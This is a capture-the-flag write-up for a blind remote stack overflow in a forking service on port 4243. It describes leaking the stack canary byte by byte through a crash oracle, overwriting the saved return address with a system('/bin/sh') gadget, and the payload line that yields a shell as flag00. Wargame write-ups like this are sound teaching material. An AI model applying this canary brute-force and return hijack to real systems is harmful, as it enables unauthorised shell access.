# level00 — bobby (blind remote pwn, port 4243)

Target: `/opt/override/bobby`, runs as **flag00**, listens on 4243. Binary is
mode 0700/flag00 (unreadable), so recon is done blind over the network.

## 1. Recon (fully blind)
- The service prints a banner, `read()`s input, prints `Input received`, loops.
- Sending long input crashes after offset ~72 → stack buffer overflow.
- Reliable oracle (no timing guesswork): sync on the prompt string.
  `recvuntil("gotten into: ") ; send ; recvuntil("Input received") ; recvuntil(prompt)`
  → prompt reappears = ALIVE ; connection closes = CRASH.

## 2. Stack layout (recovered byte-by-byte with the oracle)
```
[ 0 .. 71]  buffer / padding      (72 bytes)
[72 .. 79]  STACK CANARY          (LSB always 0x00; wrong byte -> __stack_chk_fail -> CRASH)
[80 .. 87]  saved rbx
[88 .. 95]  saved RIP             <- clean control once the canary is correct
```
The canary is randomised per server start but constant across connections
(forking server, no re-exec), so it can be leaked byte-by-byte: for each byte,
the value that keeps the service ALIVE is the real canary byte.

Recovering the saved RIP the same way gives **0x401402** → the binary is
**NON-PIE** (base 0x400000), not PIE as first assumed.

## 3. The win (confirmed from the binary; usable blind because non-PIE)
- `main` does `dup2(connfd,0)` and `dup2(connfd,1)` → the child's stdin/stdout
  are the socket.
- At **0x401397** the binary does `lea rdi,"/bin/sh" ; call system@plt`.
- So redirecting the saved RIP to 0x401397 runs `system("/bin/sh")` with I/O on
  our socket → interactive shell as flag00.
- Stack is 16-byte aligned at the hijacked `ret`, so no alignment gadget needed.

## 4. Exploit
```
payload = b"A"*72 + p64(canary) + p64(0) + p64(0x401397)
```
`exploit.py` leaks the canary at runtime, sends the payload, drops to a shell:
```
python3 exploit.py <vm-ip> 4243
# or locally on the VM:
python3 exploit.py 127.0.0.1 4243
```

## Result
```
uid=1012(flag00) gid=1014(flag00) ...
flag00 .pass -> level01 password
```

Flag (level01 password): see ./flag
